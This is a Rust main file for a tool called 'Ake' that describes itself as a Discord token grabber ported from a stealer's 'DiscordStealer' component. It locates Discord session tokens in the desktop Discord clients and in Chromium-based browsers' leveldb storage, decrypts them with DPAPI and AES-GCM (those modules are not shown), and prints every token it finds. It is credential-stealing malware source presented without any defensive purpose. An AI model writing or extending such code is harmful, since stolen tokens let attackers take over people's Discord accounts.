// Ake — Discord token grabber.
//
// Reads Discord tokens from two places:
//   1. The desktop Discord apps (Stable / PTB / Canary / Lightcord) —
//      Chromium/Electron, token in Local Storage/leveldb (AES-GCM + DPAPI).
//   2. Web browsers (Chrome, Edge, Brave, Opera, …) — silent leveldb pass,
//      same Chromium decryption scheme.
//
// Focused Rust port of the DiscordStealer part of the Akemi-3.1 guide.

mod browsers;
mod decrypt;
mod discord;
mod dpapi;
mod utils;

fn main() {
    println!("=== Ake — Discord Token Grabber ===");
    println!();

    let appdata = match std::env::var("APPDATA") {
        Ok(p) => p,
        Err(_) => {
            eprintln!("Could not read %APPDATA% — are you on Windows?");
            return;
        }
    };
    let localappdata = std::env::var("LOCALAPPDATA").unwrap_or_default();

    let appdata_p = std::path::Path::new(&appdata);
    let local_p = std::path::Path::new(&localappdata);

    // 1) Desktop Discord apps.
    println!("[1/2] Desktop Discord (Stable / PTB / Canary / Lightcord)");
    let desktop = discord::retrieve(appdata_p);
    for (channel, token) in &desktop {
        println!("  [{}-desktop] {}", channel, token);
    }
    println!();

    // 2) Web browsers (leveldb pass).
    println!("[2/2] Browsers (Chrome / Edge / Brave / Opera / …)");
    let web = browsers::retrieve(local_p, appdata_p);
    for (browser, token) in &web {
        println!("  [{}] {}", browser, token);
    }
    println!();

    let total = desktop.len() + web.len();
    if total == 0 {
        println!("No Discord tokens found.");
        println!("Check you're logged into Discord (desktop or at least one browser).");
    } else {
        println!("=== TOTAL: {} token(s) ===", total);
    }

    println!();
    println!("Press Enter to exit...");
    let mut input = String::new();
    let _ = std::io::stdin().read_line(&mut input);
}
